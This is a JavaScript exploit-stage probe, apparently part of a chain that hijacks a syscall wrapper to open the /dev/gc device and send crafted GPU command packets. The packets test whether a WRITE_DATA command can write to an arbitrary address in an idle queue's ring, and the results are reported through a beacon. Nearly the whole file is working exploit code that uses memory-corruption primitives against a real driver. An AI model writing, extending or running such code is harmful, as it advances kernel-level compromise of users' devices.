// probe313 — is WRITE_DATA accepted? Write 3 NOP dwords to queue1's ring slack
// (0xf80024c000 + 0x40000 = 0xf80028c000, an idle queue, never fetched by our
// ring) with the driver's own control word, then prove the engine still works
// with a normal config read (0x28eb should be 0x64de0005).
//   read=0x64de0005 -> WRITE_DATA accepted, no fault
//   async crash     -> the write packet faults (control/addr encoding wrong)
globalThis.POC_ROUNDS = 3;
globalThis.POC_QUIET = false;
const READ = 0x40108129, FRAME = 0xc0488131, CLOSE = 0xc0088133;
const WR_LO = 0x0028c000, WR_HI = 0x000000f8; // 0xf80028c000 queue1 slack
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let wfr = -2, closer = -2, fr2 = -2, rd2 = -2, v = 0, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function write_frame() {
  zero(F);
  write32(F + 0x30, 0xc0021000); // 4-dword NOP absorbs forced dw3
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0053700); // WRITE_DATA count=5 (7 dwords)
  write32(F + 0x08, 0x80000800); // driver control
  write32(F + 0x0c, WR_LO);
  write32(F + 0x10, WR_HI);
  write32(F + 0x14, 0x80000000);
  write32(F + 0x18, 0x80000000);
  write32(F + 0x1c, 0x00000000); // forced -> third data dword
}
function read_frame(src) {
  zero(F);
  write32(F + 0x30, 0x80000000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0xc0011000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00000000);
  write32(F + 0x10, src);
  write32(F + 0x14, 0x00000000);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.PROBE_OUTPUTS = [];
}
function u64(a) { const b = native_context.stage.backing; return BigInt(stage_view.getUint32(a - b, true)) | (BigInt(stage_view.getUint32(a - b + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) {
    write_frame();
    return [
      { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'write' },
      { address: t.errno_fn, args: [], tag: 'errno' }];
  }
  read_frame(0x28eb);
  return [
    { rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: 'close' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: 'copy' },
    { rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: 'read' },
    { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const pv = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = pv[1] === null ? -1 : Number(BigInt.asIntN(64, pv[1])); return false; }
  if (R === 1) { wfr = pv[1] === null ? -2 : Number(BigInt.asIntN(64, pv[1])); return false; }
  closer = pv[1] === null ? -2 : Number(BigInt.asIntN(64, pv[1]));
  fr2 = pv[2] === null ? -2 : Number(BigInt.asIntN(64, pv[2]));
  rd2 = pv[3] === null ? -2 : Number(BigInt.asIntN(64, pv[3]));
  v = Number((u64(ro) >> 8n) & 0xffffffffn);
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, pv[pv.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P313', `fd=${fd}|write=${wfr}|close=${closer}|copy=${fr2}|read=${rd2}|v28eb=${h(v)}|e${e}`);
}
